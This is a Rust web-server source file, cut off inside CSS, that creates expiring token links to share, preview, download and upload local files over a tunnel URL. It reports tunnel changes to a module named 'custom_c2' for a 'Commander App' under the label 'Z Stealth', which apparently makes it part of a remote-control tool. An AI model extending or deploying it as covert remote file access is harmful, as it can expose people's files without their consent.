use actix_files::NamedFile;
use actix_multipart::Multipart;
use actix_web::{delete, get, post, web, Error, HttpRequest, HttpResponse, Responder};
use chrono::{DateTime, Utc};
use futures_util::StreamExt;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::path::{Component, Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;
use tokio::io::AsyncWriteExt;
use tokio::sync::RwLock;
use uuid::Uuid;

/// Global tunnel URL — set by main.rs after tunnel is established
pub static TUNNEL_URL: std::sync::OnceLock<Arc<RwLock<String>>> = std::sync::OnceLock::new();
pub static GLOBAL_SHARE_STATE: std::sync::OnceLock<Arc<ShareState>> = std::sync::OnceLock::new();

pub fn init_tunnel_url_store() -> Arc<RwLock<String>> {
    TUNNEL_URL.get_or_init(|| Arc::new(RwLock::new(String::new()))).clone()
}

pub fn get_global_share_state() -> Arc<ShareState> {
    GLOBAL_SHARE_STATE.get_or_init(|| Arc::new(ShareState::new())).clone()
}

pub async fn set_tunnel_url(url: String) {
    let store = TUNNEL_URL.get_or_init(|| Arc::new(RwLock::new(String::new())));
    {
        let mut write_lock = store.write().await;
        if *write_lock == url {
            return;
        }
        *write_lock = url.clone();
    }

    // Push tunnel_changed to Commander App via SSE
    crate::integrations::custom_c2::events::push(
        "tunnel_changed",
        serde_json::json!({ "new_url": &url, "ts": chrono::Utc::now().to_rfc3339() }),
    );

    let share_state = get_global_share_state();
    let url_clone = url.clone();
    tokio::spawn(async move {
        // Re-publish all file-share tokens
        sync_all_active_shares(&share_state, &url_clone).await;
        // Re-publish all chat invite tokens so old links still work after ngrok restart
        crate::messager::republish_all_invite_tokens(&url_clone).await;
    });
}


pub async fn get_tunnel_url() -> String {
    if let Some(store) = TUNNEL_URL.get() {
        store.read().await.clone()
    } else {
        String::new()
    }
}

fn sha256(input: &str) -> String {
    use sha2::{Sha256, Digest};
    let mut hasher = Sha256::new();
    hasher.update(input.as_bytes());
    format!("{:x}", hasher.finalize())
}

pub async fn sync_all_active_shares(share_state: &ShareState, tunnel_url: &str) {
    // Note: KVDB sync feature removed
    // Shares now work only with current tunnel URLs
    let tokens = share_state.get_all_active_tokens().await;
    log::debug!("Active share tokens: {} (KVDB sync disabled)", tokens.len());
}


#[derive(Clone, Copy, Debug, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum ShareMode {
    ViewOnly,
    Download,
    Upload,
    Admin,
}

impl ShareMode {
    fn from_str(value: &str) -> Option<Self> {
        match value.to_ascii_lowercase().as_str() {
            "view" | "viewonly" | "view_only" => Some(Self::ViewOnly),
            "download" | "read" => Some(Self::Download),
            "upload" | "write" | "edit" => Some(Self::Upload),
            "admin" => Some(Self::Admin),
            _ => None,
        }
    }

    fn can_download(self) -> bool {
        matches!(self, Self::Download | Self::Admin)
    }

    fn can_upload(self) -> bool {
        matches!(self, Self::Upload | Self::Admin)
    }

    fn label(self) -> &'static str {
        match self {
            Self::ViewOnly => "View Only",
            Self::Download => "Download",
            Self::Upload => "Edit / Upload",
            Self::Admin => "Admin",
        }
    }

    fn badge_color(self) -> &'static str {
        match self {
            Self::ViewOnly => "#6366f1",
            Self::Download => "#0ea5e9",
            Self::Upload => "#22c55e",
            Self::Admin => "#f59e0b",
        }
    }
}

#[derive(Clone, Debug)]
struct ShareVisitor {
    visitor_id: String,
    ip: String,
    user_agent: String,
    first_seen: DateTime<Utc>,
    last_seen: DateTime<Utc>,
    visits: u32,
}

#[derive(Clone, Debug)]
pub struct ShareLink {
    pub token: String,
    pub root_path: PathBuf,
    pub mode: ShareMode,
    pub expires_at: DateTime<Utc>,
    pub created_at: DateTime<Utc>,
    pub max_people: usize,
    visitors: Arc<RwLock<HashMap<String, ShareVisitor>>>,
}

pub struct ShareState {
    links: RwLock<HashMap<String, ShareLink>>,
}

impl ShareState {
    pub fn new() -> Self {
        Self {
            links: RwLock::new(HashMap::new()),
        }
    }

    pub async fn create_share(&self, root_path: PathBuf, mode: ShareMode, ttl: Duration) -> String {
        self.create_share_with_limit(root_path, mode, ttl, 2).await
    }

    pub async fn create_share_with_limit(
        &self,
        root_path: PathBuf,
        mode: ShareMode,
        ttl: Duration,
        max_people: usize,
    ) -> String {
        let token = Uuid::new_v4().to_string();
        let now = Utc::now();
        let link = ShareLink {
            token: token.clone(),
            root_path,
            mode,
            expires_at: now + chrono::Duration::from_std(ttl).unwrap_or_else(|_| chrono::Duration::minutes(60)),
            created_at: now,
            max_people: max_people.max(1),
            visitors: Arc::new(RwLock::new(HashMap::new())),
        };

        self.links.write().await.insert(token.clone(), link);
        
        // Note: KVDB sync feature removed - no longer publishing to external registry
        let _t_url = get_tunnel_url().await;
        
        token
    }

    pub async fn get_share(&self, token: &str) -> Option<ShareLink> {
        let link = {
            let links = self.links.read().await;
            links.get(token).cloned()
        }?;

        if Utc::now() > link.expires_at {
            self.links.write().await.remove(token);
            return None;
        }

        Some(link)
    }

    pub async fn list_shares(&self) -> Vec<ShareLink> {
        let links = self.links.read().await;
        links.values().cloned().collect()
    }

    pub async fn revoke_share(&self, token: &str) -> bool {
        let mut links = self.links.write().await;
        links.remove(token).is_some()
    }

    pub async fn get_all_active_tokens(&self) -> Vec<String> {
        let now = Utc::now();
        let links = self.links.read().await;
        links.iter()
            .filter(|(_, link)| now <= link.expires_at)
            .map(|(token, _)| token.clone())
            .collect()
    }
}

impl Default for ShareState {
    fn default() -> Self {
        Self::new()
    }
}

#[derive(Debug, Deserialize)]
pub struct CreateShareRequest {
    pub path: String,
    pub mode: String,
    pub minutes: Option<u64>,
    pub max_people: Option<usize>,
}

#[derive(Debug, Serialize)]
pub struct CreateShareResponse {
    pub token: String,
    pub url_path: String,
    pub mode: ShareMode,
    pub minutes: u64,
    pub max_people: usize,
    pub expires_at: String,
    pub admin_url: String,
}

async fn is_authenticated(req: &HttpRequest) -> bool {
    crate::security::authentication::is_session_valid(req).await
}

fn safe_relative_path(value: &str) -> Option<PathBuf> {
    let decoded = urlencoding::decode(value).ok()?;
    let candidate = Path::new(decoded.as_ref());
    let mut clean = PathBuf::new();

    for component in candidate.components() {
        match component {
            Component::Normal(part) => clean.push(part),
            Component::CurDir => {}
            Component::ParentDir | Component::Prefix(_) | Component::RootDir => return None,
        }
    }

    Some(clean)
}

fn resolve_shared_path(root_path: &Path, relative_path: &str) -> Option<PathBuf> {
    let root = root_path.canonicalize().ok()?;

    if root.is_file() {
        return if relative_path.trim().is_empty() {
            Some(root)
        } else {
            None
        };
    }

    let relative = safe_relative_path(relative_path)?;
    let requested = root.join(relative);

    if requested.exists() {
        let requested = requested.canonicalize().ok()?;
        if requested.starts_with(&root) {
            return Some(requested);
        }
    }

    None
}

fn resolve_upload_dir(root_path: &Path, relative_path: &str) -> Option<PathBuf> {
    let root = root_path.canonicalize().ok()?;
    if !root.is_dir() {
        return None;
    }

    let relative = safe_relative_path(relative_path)?;
    let requested = root.join(relative);

    if requested.exists() {
        let requested = requested.canonicalize().ok()?;
        if requested.is_dir() && requested.starts_with(&root) {
            return Some(requested);
        }
        return None;
    }

    if requested.starts_with(&root) {
        return Some(requested);
    }

    None
}

fn html_escape(value: &str) -> String {
    htmlescape::encode_minimal(value)
}

fn identify_visitor(req: &HttpRequest) -> (String, String, String) {
    let ip = req
        .connection_info()
        .realip_remote_addr()
        .map(str::to_owned)
        .or_else(|| req.peer_addr().map(|addr| addr.ip().to_string()))
        .unwrap_or_else(|| "unknown-ip".to_string());

    let user_agent = req
        .headers()
        .get("user-agent")
        .and_then(|value| value.to_str().ok())
        .unwrap_or("unknown-agent");

    (format!("{}|{}", ip, user_agent), ip, user_agent.to_string())
}

async fn enforce_share_limit(share: &ShareLink, req: &HttpRequest) -> Result<(), HttpResponse> {
    let (visitor_id, ip, user_agent) = identify_visitor(req);
    let mut visitors = share.visitors.write().await;
    let now = Utc::now();

    if let Some(existing) = visitors.get_mut(&visitor_id) {
        existing.last_seen = now;
        existing.visits += 1;
        return Ok(());
    }

    if visitors.len() >= share.max_people {
        return Err(HttpResponse::Forbidden().body("Share link visitor limit reached"));
    }

    visitors.insert(
        visitor_id.clone(),
        ShareVisitor {
            visitor_id,
            ip,
            user_agent,
            first_seen: now,
            last_seen: now,
            visits: 1,
        },
    );
    Ok(())
}

fn format_expiry(expires_at: &DateTime<Utc>) -> String {
    expires_at.format("%Y-%m-%d %H:%M:%S UTC").to_string()
}

fn render_shared_file_page(token: &str, share: &ShareLink, relative_path: &str, file_name: &str) -> String {
    let encoded_path = urlencoding::encode(relative_path);
    let ext = file_name.rsplit('.').next().unwrap_or("").to_ascii_lowercase();
    let raw_url = format!("/s/{}/raw?p={}", token, encoded_path);

    // Build the preview element based on file type
    let preview_html = match ext.as_str() {
        "pdf" => format!(
            r#"<iframe src="{}" style="width:100%;height:82vh;border:0;border-radius:0.75rem;background:white;"></iframe>"#,
            raw_url
        ),
        "chat" => format!(
            r#"<iframe src="/chat/viewer?share_token={}&p={}" style="width:100%;height:82vh;border:0;border-radius:0.75rem;background:transparent;"></iframe>"#,
            token, encoded_path
        ),
        "png" | "jpg" | "jpeg" | "gif" | "webp" | "svg" | "bmp" | "ico" => format!(
            r#"<div style="text-align:center;padding:1rem;"><img src="{}" alt="{}" style="max-width:100%;max-height:82vh;border-radius:0.75rem;object-fit:contain;"></div>"#,
            raw_url, html_escape(file_name)
        ),
        "mp4" | "webm" | "mov" | "mkv" | "avi" => format!(
            r#"<video controls style="width:100%;max-height:82vh;border-radius:0.75rem;background:#000;"><source src="{}"></video>"#,
            raw_url
        ),
        "mp3" | "wav" | "ogg" | "flac" | "aac" | "m4a" => format!(
            r#"<div style="padding:2rem;text-align:center;"><audio controls src="{}" style="width:100%;max-width:600px;"></audio></div>"#,
            raw_url
        ),
        "txt" | "md" | "log" | "json" | "xml" | "csv" | "yaml" | "yml" | "toml" | "ini" |
        "rs" | "py" | "js" | "ts" | "html" | "css" | "c" | "cpp" | "h" | "java" | "go" |
        "rb" | "php" | "sh" | "bat" | "ps1" | "sql" | "r" | "swift" | "kt" | "dart" => format!(
            r#"<iframe src="{}" style="width:100%;height:82vh;border:0;border-radius:0.75rem;background:#1e293b;color:#e2e8f0;"></iframe>"#,
            raw_url
        ),
        _ => format!(
            r#"<div style="text-align:center;padding:3rem;color:#94a3b8;"><p style="font-size:1.25rem;">Preview not available for this file type</p><p>Use the download button to save the file.</p></div>"#
        ),
    };

    let download_btn = if share.mode.can_download() {
        format!(r#"<a class="btn dl" href="/s/{}/download?p={}">⬇ Download</a>"#, token, encoded_path)
    } else {
        String::new()
    };

    format!(
        r#"<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>{file_name} — Shared Preview</title>
    <style>
        * {{ box-sizing: border-box; margin: 0; padding: 0; }}
        body {{ font-family: 'Inter', -apple-system, sans-serif; background: #0A0B1A; color: #f8fafc; min-height: 100vh; }}
        .topbar {{ display: flex; gap: 0.75rem; align-items: center; justify-content: space-between; flex-wrap: wrap; padding: 1rem 1.5rem; background: rgba(26,27,43,0.85); backdrop-filter: blur(12px); border-bottom: 1px solid rgba(255,255,255,0.08); position: sticky; top: 0; z-index: 10; }}
        .topbar h1 {{ font-size: 1.1rem; font-weight: 700; word-break: break-all; }}
        .meta {{ color: #94a3b8; font-size: 0.85rem; }}
        .btn {{ display: inline-flex; align-items: center; gap: 0.35rem; padding: 0.6rem 1.1rem; border-radius: 0.6rem; font-weight: 600; text-decoration: none; font-size: 0.9rem; transition: all 0.2s; }}
        .btn.back {{ background: rgba(255,255,255,0.08); color: #e2e8f0; }}
        .btn.back:hover {{ background: rgba(255,255,255,0.14); }}
        .btn.dl {{ background: linear-gradient(135deg,#6d28d9,#4f46e5); color: #fff; }}
        .btn.dl:hover {{ transform: translateY(-1px); box-shadow: 0 4px 12px rgba(109,40,217,0.4); }}
        .preview {{ padding: 0; }}
        .badge {{ display: inline-block; padding: 0.2rem 0.6rem; border-radius: 0.4rem; font-size: 0.75rem; font-weight: 600; }}
    </style>
</head>
<body>
    <div class="topbar">
        <div>
            <h1>{file_name}</h1>
            <div class="meta">Expires: {expires} &nbsp;|&nbsp; Mode: <span class="badge" style="background:{badge_bg}20;color:{badge_bg}">{mode_label}</span></div>
        </div>
        <div style="display:flex; gap:.75rem; flex-wrap:wrap;">
            <a class="btn back" href="/s/{token}">← Back</a>
            {download_btn}
        </div>
    </div>
    <div class="preview">{preview_html}</div>
</body>
</html>"#,
        file_name = html_escape(file_name),
        expires = format_expiry(&share.expires_at),
        badge_bg = share.mode.badge_color(),
        mode_label = share.mode.label(),
        token = token,
        download_btn = download_btn,
        preview_html = preview_html,
    )
}

fn render_shared_listing(
    token: &str,
    share: &ShareLink,
    dir: &Path,
    relative_path: &str,
    claimed_slots: usize,
) -> String {
    let mut dir_items = String::new();
    let mut file_items = String::new();

    if let Ok(entries) = std::fs::read_dir(dir) {
        let mut entries: Vec<_> = entries.flatten().collect();
        entries.sort_by_key(|entry| entry.file_name().to_string_lossy().to_ascii_lowercase());

        for entry in entries {
            let path = entry.path();
            let name = entry.file_name().to_string_lossy().to_string();
            let child_relative = if relative_path.is_empty() {
                name.clone()
            } else {
                format!("{}/{}", relative_path.trim_matches('/'), name)
            };
            let encoded = urlencoding::encode(&child_relative);
            let escaped_name = html_escape(&name);

            if path.is_dir() {
                dir_items.push_str(&format!(
                    r#"<a href="/s/{token}?p={encoded}" class="item folder"><span class="item-icon">📁</span><span class="item-name">{name}</span><span class="item-arrow">→</span></a>"#,
                    token = token, encoded = encoded, name = escaped_name
                ));
            } else {
                let ext = name.rsplit('.').next().unwrap_or("").to_ascii_uppercase();
                let size = path.metadata().map(|m| {
                    let b = m.len();
                    if b < 1024 { format!("{} B", b) }
                    else if b < 1024 * 1024 { format!("{:.1} KB", b as f64 / 1024.0) }
                    else { format!("{:.1} MB", b as f64 / (1024.0 * 1024.0)) }
                }).unwrap_or_default();

                let preview_link = format!(r#"<a href="/s/{}/preview?p={}" class="act-btn view">👁 View</a>"#, token, encoded);
                let dl_link = if share.mode.can_download() {
                    format!(r#"<a href="/s/{}/download?p={}" class="act-btn dl">⬇ Download</a>"#, token, encoded)
                } else { String::new() };

                file_items.push_str(&format!(
                    r#"<div class="item file"><span class="item-icon">📄</span><span class="item-name">{name}<span class="item-meta">{ext} · {size}</span></span><div class="item-actions">{preview}{dl}</div></div>"#,
                    name = escaped_name, ext = ext, size = size, preview = preview_link, dl = dl_link
                ));
            }
        }
    }

    let upload_form = if share.mode.can_upload() {
        format!(
            r#"<form class="upload-form" action="/s/{}/upload?p={}" method="post" enctype="multipart/form-data">
                <input type="file" name="file" multiple>
                <button type="submit" class="act-btn dl">⬆ Upload</button>
            </form>"#,
            token, urlencoding::encode(relative_path)
        )
    } else { String::new() };

    let parent_link = if !relative_path.is_empty() {
        let parent = relative_path.rsplit_once('/').map(|(p, _)| p).unwrap_or("");
        format!(r#"<a href="/s/{}?p={}" class="item folder parent"><span class="item-icon">⬆</span><span class="item-name">..</span></a>"#, token, urlencoding::encode(parent))
    } else { String::new() };

    let display_path = if relative_path.is_empty() { "/" } else { relative_path };

    format!(
        r#"<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Shared Files</title>
    <style>
        * {{ box-sizing: border-box; margin: 0; padding: 0; }}
        body {{ font-family: 'Inter', -apple-system, sans-serif; background: #0A0B1A; color: #f8fafc; min-height: 100vh; }}
        .topbar {{ padding: 1.25rem 1.5rem; background: rgba(26,27,43,0.85); backdrop-filter: blur(12px); border-bottom: 1px solid rgba(255,255,255,0.08); position: sticky; top: 0; z-index: 10; }}
        .topbar h1 {{ font-size: 1.3rem; font-weight: 700; margin-bottom: 0.35rem; }}
        .meta {{ color: #94a3b8; font-size: 0.85rem; display: flex; gap: 1rem; flex-wrap: wrap; align-items: center; }}
        .badge {{ display: inline-block; padding: 0.15rem 0.55rem; border-radius: 0.4rem; font-size: 0.75rem; font-weight: 600; }}
        .path-label {{ margin: 1.25rem 1.5rem 0.5rem; color: #64748b; font-size: 0.85rem; font-weight: 600; }}
        .listing {{ padding: 0 1.5rem 2rem; max-width: 900px; }}
        .item {{ display: flex; align-items: center; gap: 0.75rem; padding: 0.85rem 1rem; border-radius: 0.75rem; margin-bottom: 0.35rem; text-decoration: none; color: #f8fafc; transition: background 0.15s; }}
        .item:hover {{ background: rgba(255,255,255,0.06); }}
        .item-icon {{ font-size: 1.3rem; flex-shrink: 0; }}
        .item-name {{ flex: 1; font-weight: 500; min-width: 0; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }}
        .item-meta {{ display: block; font-size: 0.75rem; color: #64748b; font-weight: 400; }}
        .item-arrow {{ color: #64748b; font-size: 0.9rem; }}
        .item.folder {{ cursor: pointer; }}
        .item.parent {{ color: #94a3b8; }}
        .item-actions {{ display: flex; gap: 0.4rem; flex-shrink: 0; }}
        .act-btn {{ display: inline-flex; align-items: center; gap: 0.25rem; padding: 0.4rem 0.75rem; border-radius: 0.5rem; font-size: 0.8rem; font-weight: 600; text-decoration: none; border: none; cursor: pointer; transition: all 0.15s; }}
        .act-btn.view {{ background: rgba(99,102,241,0.15); color: #818cf8; }}
        .act-btn.view:hover {{ background: rgba(99,102,241,0.25); }}
        .act-btn.dl {{ background: rgba(109,40,217,0.15); color: #a78bfa; }}
        .act-btn.dl:hover {{ background: rgba(109,40,217,0.3); }}
        .upload-form {{ display: flex; align-items: center; gap: 0.75rem; padding: 1rem 1.5rem; flex-wrap: wrap; }}
        .upload-form input[type=file] {{ color: #94a3b8; }}
        .divider {{ height: 1px; background: rgba(255,255,255,0.06); margin: 0.5rem 1.5rem; }}
        .empty {{ text-align: center; padding: 3rem; color: #64748b; }}
    </style>
</head>
<body>
    <div class="topbar">
        <h1>📂 Shared Files</h1>
        <div class="meta">
            <span>Mode: <span class="badge" style="background:{badge_bg}20;color:{badge_bg}">{mode_label}</span></span>
            <span>👥 {visitors} / {max_people}</span>
            <span>Expires: {expires}</span>
        </div>
    </div>
    {upload_form}
    <div class="path-label">{display_path}</div>
    <div class="listing">
        {parent_link}
        {dir_items}
        {file_items}
    </div>
</body>
</html>"#,
        badge_bg = share.mode.badge_color(),
        mode_label = share.mode.label(),
        visitors = claimed_slots,
        max_people = share.max_people,
        expires = format_expiry(&share.expires_at),
        upload_form = upload_form,
        display_path = html_escape(display_path),
        parent_link = parent_link,
        dir_items = dir_items,
        file_items = file_items,
    )
}

fn render_admin_shares_page(shares: &[(ShareLink, usize)]) -> String {
    let mut cards = String::new();

    for (share, visitor_count) in shares {
        let mode_label = share.mode.label();
        let mode_color = share.mode.badge_color();
        let path_str = html_escape(&share.root_path.display().to_string());
        let expires_iso = share.expires_at.format("%Y-%m-%dT%H:%M:%SZ").to_string();
        let expires_display = format_expiry(&share.expires_at);
        let token = html_escape(&share.token);
        let is_expired = Utc::now() > share.expires_at;
        let expired_class = if is_expired { "share-card expired" } else { "share-card" };

        cards.push_str(&format!(
            r#"<div id="card-{raw_token}" class="{expired_class}" data-expires="{expires_iso}">
  <div class="share-card-header">
    <span class="mode-badge" style="background:{mode_color}20;color:{mode_color};border-color:{mode_color}40">{mode_label}</span>
    <span class="visitor-pill">👥 {visitor_count} / {max}</span>
    <button class="revoke-btn" onclick="revokeShare('{raw_token}')" title="Revoke share">✕ Revoke</button>
  </div>
  <div class="share-token"><code>{token}</code></div>
  <div class="share-path" title="{path_str}">{path_str}</div>
  <div class="share-meta">
    <span>Expires: <strong class="countdown" data-expires="{expires_iso}">{expires_display}</strong></span>
  </div>
  <div class="share-actions">
    <a href="/s/{raw_token}" target="_blank" class="share-link-btn">🔗 Open Link</a>
    <a href="/admin/share/{raw_token}" class="share-link-btn secondary">👁 Visitors</a>
    <button class="copy-btn" onclick="copyLink('/s/{raw_token}')">📋 Copy</button>
  </div>
</div>"#,
            expired_class = expired_class,
            expires_iso = expires_iso,
            mode_label = mode_label,
            mode_color = mode_color,
            visitor_count = visitor_count,
            max = share.max_people,
            raw_token = share.token,
            token = token,
            path_str = path_str,
            expires_display = expires_display,
        ));
    }

    let empty_state = if shares.is_empty() {
        r#"<div class="empty-state"><div class="empty-icon">🔗</div><p>No active share links</p><p class="empty-sub">Use the ⋮ menu on any file or folder to generate a share link.</p></div>"#
    } else {
        ""
    };

    format!(r#"<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>Share Monitor — Z Stealth</title>
  <link href="https://fonts.googleapis.com/css2?family=Plus+Jakarta+Sans:wght@400;500;600;700&display=swap" rel="stylesheet">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
  <style>
    :root {{
      --primary-color: #6D28D9;
      --primary-dark: #5B21B6;
      --primary-light: #7C3AED;
      --secondary-color: #7C3AED;
      --background-color: #0A0B1A;
      --card-background: #1A1B2B;
      --text-primary: #FFFFFF;
      --text-secondary: #94A3B8;
      --border-color: #2D2E3D;
      --hover-color: #5B21B6;
      --success-color: #22c55e;
      --error-color: #EF4444;
      --warning-color: #f59e0b;
      --glass-bg: rgba(26, 27, 43, 0.7);
      --glass-border: rgba(255, 255, 255, 0.08);
      --shadow-sm: 0 1px 2px 0 rgba(0, 0, 0, 0.35);
      --shadow-md: 0 6px 12px -2px rgba(0, 0, 0, 0.45);
      --shadow-lg: 0 22px 35px -8px rgba(0, 0, 0, 0.55);
      --shadow-xl: 0 30px 50px -12px rgba(0, 0, 0, 0.65);
    }}
    * {{margin:0;padding:0;box-sizing:border-box}}
    body {{font-family:'Plus Jakarta Sans',system-ui,sans-serif;background:var(--background-color);color:var(--text-primary);min-height:100vh}}
    
    /* Enhanced Navigation Bar */
    .navbar {{
        display: flex;
        justify-content: space-between;
        align-items: center;
        padding: 1.25rem 2rem;
        background: var(--glass-bg);
        border-bottom: 1px solid var(--glass-border);
        box-shadow: var(--shadow-lg);
        position: sticky;
        top: 0;
        z-index: 100;
        backdrop-filter: blur(10px);
        -webkit-backdrop-filter: blur(10px);
        transition: all 0.3s ease;
    }}
    .navbar:hover {{
        box-shadow: var(--shadow-xl);
        background: var(--card-background);
    }}
    .nav-controls {{
        display: flex;
        align-items: center;
        gap: 0.5rem;
        background: rgba(0, 0, 0, 0.25);
        padding: 0.25rem 0.5rem;
        border-radius: 0.75rem;
        border: 1px solid var(--border-color);
    }}
    .nav-btn {{
        background: transparent;
        border: none;
        color: var(--text-secondary);
        font-size: 0.95rem;
        cursor: pointer;
        padding: 0.4rem 0.6rem;
        border-radius: 0.5rem;
        display: flex;
        align-items: center;
        justify-content: center;
        transition: all 0.2s ease;
        text-decoration: none;
    }}
    .nav-btn:hover {{
        color: var(--text-primary);
        background: rgba(255, 255, 255, 0.08);
    }}
    .navbar-brand {{
        display: flex;
        align-items: center;
        gap: 1.25rem;
        text-decoration: none;
        color: var(--text-primary);
        transition: all 0.3s ease;
    }}
    .navbar-brand:hover {{
        transform: translateX(3px);
    }}
    .navbar-logo {{
        height: 40px;
        width: 40px;
        border-radius: 12px;
        background: var(--background-color);
        padding: 8px;
        box-shadow: var(--shadow-md);
        transition: all 0.3s ease;
        color: var(--primary-color);
    }}
    .navbar-brand:hover .navbar-logo {{
        transform: rotate(5deg) scale(1.1);
        box-shadow: var(--shadow-lg);
    }}
    .navbar-title {{
        font-size: 1.5rem;
        font-weight: 700;
        letter-spacing: -0.02em;
        background: linear-gradient(135deg, var(--primary-color), var(--secondary-color));
        -webkit-background-clip: text;
        -webkit-text-fill-color: transparent;
        background-clip: text;
    }}
    .navbar-links {{
        display: flex;
        gap: 1.75rem;
        align-items: center;
    }}
    .navbar-link {{
        color: var(--text-secondary);
        text-decoration: none;
        font-weight: 500;
        font-size: 1rem;
        transition: all 0.3s ease;
        padding: 0.75rem 1rem;
        border-radius: 0.75rem;
        position: relative;
    }}
    .navbar-link:hover {{
        color: var(--primary-color);
        background: rgba(109, 40, 217, 0.14);
        transform: translateY(-2px);
    }}
    .navbar-link.active {{
        color: var(--primary-color);
        font-weight: 600;
        background: rgba(109, 40, 217, 0.2);
    }}
    .navbar-link.active::after {{
        content: '';
        position: absolute;
        bottom: -2px;
        left: 1rem;
        right: 1rem;
        height: 2px;
        background: linear-gradient(90deg, var(--primary-color), var(--secondary-color));
        border-radius: 2px;
        animation: slideIn 0.3s ease;
    }}
    @keyframes slideIn {{
        from {{ transform: scaleX(0); }}
        to {{ transform: scaleX(1); }}
    }}

    .page{{max-width:1280px;margin:0 auto;padding:2rem}}
    .page-header{{margin-bottom:2rem}}
    .page-title{{font-size:2rem;font-weight:700;margin-bottom:.25rem}}
    .page-sub{{color:var(--text-secondary)}}
    .stats-row{{display:flex;gap:1rem;margin-bottom:2rem;flex-wrap:wrap}}
    .stat-chip{{background:var(--card-background);border:1px solid var(--border-color);border-radius:.875rem;padding:.875rem 1.25rem;flex:1;min-width:120px;text-align:center}}
    .stat-chip .num{{font-size:1.75rem;font-weight:700;background:linear-gradient(135deg,var(--primary-color),var(--primary-light));-webkit-background-clip:text;-webkit-text-fill-color:transparent;background-clip:text}}
    .stat-chip .lbl{{font-size:.8125rem;color:var(--text-secondary);margin-top:.125rem}}
    .grid{{display:grid;grid-template-columns:repeat(auto-fill,minmax(340px,1fr));gap:1.25rem}}
    .share-card{{background:var(--card-background);border:1px solid var(--border-color);border-radius:1.125rem;padding:1.25rem;transition:all .3s;position:relative;overflow:hidden}}
    .share-card:hover{{border-color:var(--primary-color);transform:translateY(-3px);box-shadow:0 12px 24px rgba(0,0,0,.4)}}
    .share-card.expired{{opacity:.55;filter:grayscale(.4)}}
    .share-card-header{{display:flex;align-items:center;gap:.5rem;margin-bottom:.875rem}}
    .mode-badge{{font-size:.75rem;font-weight:600;padding:.3rem .7rem;border-radius:.375rem;border:1px solid;letter-spacing:.3px}}
    .visitor-pill{{font-size:.8rem;color:var(--text-secondary);margin-left:auto}}
    .revoke-btn{{background:rgba(239,68,68,.12);color:#ef4444;border:1px solid rgba(239,68,68,.3);border-radius:.5rem;padding:.3rem .7rem;font-size:.8rem;cursor:pointer;transition:all .2s}}
    .revoke-btn:hover{{background:#ef4444;color:#fff}}
    .share-token{{font-size:.8125rem;color:var(--text-secondary);margin-bottom:.5rem;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}}
    .share-token code{{color:#fcd34d;font-size:.8rem}}
    .share-path{{font-size:.875rem;color:var(--text-secondary);overflow:hidden;text-overflow:ellipsis;white-space:nowrap;margin-bottom:.75rem;padding:.5rem .75rem;background:rgba(0,0,0,.2);border-radius:.5rem}}
    .share-meta{{font-size:.875rem;color:var(--text-secondary);margin-bottom:.875rem}}
    .countdown{{color:var(--warning-color);font-weight:600}}
    .countdown.critical{{color:var(--error-color)}}
    .share-actions{{display:flex;gap:.5rem;flex-wrap:wrap}}
    .share-link-btn{{display:inline-flex;align-items:center;gap:.35rem;padding:.5rem .875rem;border-radius:.625rem;background:rgba(109,40,217,.18);color:var(--primary-light);text-decoration:none;font-size:.8125rem;font-weight:600;border:1px solid rgba(109,40,217,.3);transition:all .2s}}
    .share-link-btn:hover{{background:var(--primary-color);color:#fff;border-color:var(--primary-color)}}
    .share-link-btn.secondary{{background:rgba(148,163,184,.1);color:var(--text-secondary);border-color:var(--border-color)}}
    .share-link-btn.secondary:hover{{background:rgba(148,163,184,.2);color:var(--text-primary)}}
    .copy-btn{{display:inline-flex;align-items:center;gap:.35rem;padding:.5rem .875rem;border-radius:.625rem;background:transparent;color:var(--text-secondary);font-size:.8125rem;font-weight:600;border:1px solid var(--border-color);cursor:pointer;transition:all .2s}}
    .copy-btn:hover{{background:var(--card-background);color:var(--text-primary)}}
    .empty-state{{text-align:center;padding:4rem 2rem;color:var(--text-secondary);border:1px dashed var(--border-color);border-radius:1.125rem}}
    .empty-icon{{font-size:3rem;margin-bottom:1rem}}
    .empty-sub{{font-size:.875rem;margin-top:.5rem}}
    .toast{{position:fixed;bottom:1.5rem;right:1.5rem;background:var(--card-background);border:1px solid var(--border-color);padding:.875rem 1.25rem;border-radius:.875rem;color:var(--text-primary);font-size:.9rem;box-shadow:0 8px 24px rgba(0,0,0,.4);z-index:9999;transition:opacity .3s}}
    .toast.hide{{opacity:0}}
    @keyframes twinkle{{0%,100%{{opacity:.2;transform:scale(.8)}}50%{{opacity:1;transform:scale(1.1)}}}}
    body::before{{content:'';position:fixed;inset:0;background-image:radial-gradient(1px 1px at 10% 20%,rgba(255,255,255,.8) 50%,transparent 50%),radial-gradient(2px 2px at 30% 80%,rgba(255,255,255,.6) 50%,transparent 50%),radial-gradient(1.5px 1.5px at 80% 30%,rgba(255,255,255,.7) 50%,transparent 50%);background-repeat:repeat;animation:twinkle 4s infinite;opacity:.2;z-index:0;pointer-events:none}}
    .page{{position:relative;z-index:1}}
    nav{{position:relative;z-index:2}}
    .btn-logout{{background:transparent;border:none;cursor:pointer;font-family:inherit}}
    @media (max-width: 768px) {{
        .page{{padding:1rem}}
        .navbar{{padding:0.75rem 1rem;flex-wrap:wrap;gap:0.75rem;justify-content:space-between}}
        .navbar-brand{{order:1}}
        .navbar-links{{order:2;gap:0.5rem}}
        .navbar-link{{padding:0.4rem 0.6rem;font-size:0.875rem}}
        .nav-controls{{order:3;width:100%;justify-content:center;margin-top:0.25rem}}
        .navbar-title{{font-size:1.25rem}}
        .page-header{{margin-bottom:1.5rem}}
        .page-title{{font-size:1.75rem}}
        .stats-row{{gap:0.75rem;margin-bottom:1.5rem}}
        .stat-chip{{padding:0.75rem 1rem}}
    }}
    @media (max-width: 480px) {{
        .page{{padding:0.75rem}}
        .navbar{{padding:0.5rem 0.75rem;gap:0.5rem}}
